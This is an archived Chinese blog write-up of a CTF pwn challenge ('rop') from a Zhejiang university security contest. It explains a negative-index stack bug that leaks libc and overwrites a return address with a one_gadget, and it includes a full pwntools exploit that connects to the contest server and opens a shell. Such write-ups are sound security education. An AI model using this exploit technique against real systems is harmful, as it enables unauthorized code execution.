---
title: 第八届浙江省大学生网络与信息安全竞赛 初赛 - rop
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2026/03/20/qual.rop
published_at: '2026-03-20'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- ROP
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:22a0a9002fcf2e239ff96332353742042c102f995a2e37333edbc064c838b4dc
---

> **原文标题**：第八届浙江省大学生网络与信息安全竞赛 初赛 - rop
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2026/03/20/qual.rop>
> **发布日期**：2026-03-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> easy rop

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | amd64 |
| RELRO | Partial |
| Canary | on |
| NX | on |
| PIE | off |
| strip | yes |
| libc | 2.31-0ubuntu9.16 |

## 解题思路

题目可以往栈上压入数据，也可以根据索引从栈上弹出数据，索引没有做判断，可以为负数。
首先通过负数泄露libc。注意到在input函数返回时，rdx为当前栈上的索引，当我们pop一个数字后，
再输入一个数字，刚好能覆盖到input函数的返回地址，并且使得rdx正好变为0。
此时寄存器状态刚好满足one_gagdet的条件，因此我们只需要写入一个one_gadget就可以拿shell了。

![](./images/01.webp)

![](./images/02.webp)

![](./images/03.webp)

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux', 'splitw', '-h']
context.arch = 'amd64'
def GOLD_TEXT(x): return f'\x1b[33m{x}\x1b[0m'
EXE = './rop'

def payload(lo: int):
    global t
    if lo:
        t = process(EXE)
        if lo & 2:
            gdb.attach(t)
    else:
        t = remote('45.40.247.139', 18604)
    elf = ELF(EXE)
    libc = elf.libc

    def do_input(number: int):
        t.sendlineafter(b'output.', b'1')
        t.sendlineafter(b'your number', str(number).encode())

    def do_output(idx: int) -> int:
        t.sendlineafter(b'output.', b'2')
        t.sendlineafter(b'index', str(idx).encode())
        t.recvuntil(b'your number:\n')
        return int(t.recvline())

    libc_base = do_output(-22) - libc.symbols['_IO_2_1_stdout_']
    success(GOLD_TEXT(f'Leak libc_base: {libc_base:#x}'))

    do_input(libc_base + 0xe3b01) # one_gadget

    t.clean()
    t.interactive()
    t.close()
```

![flag](./images/04.webp)
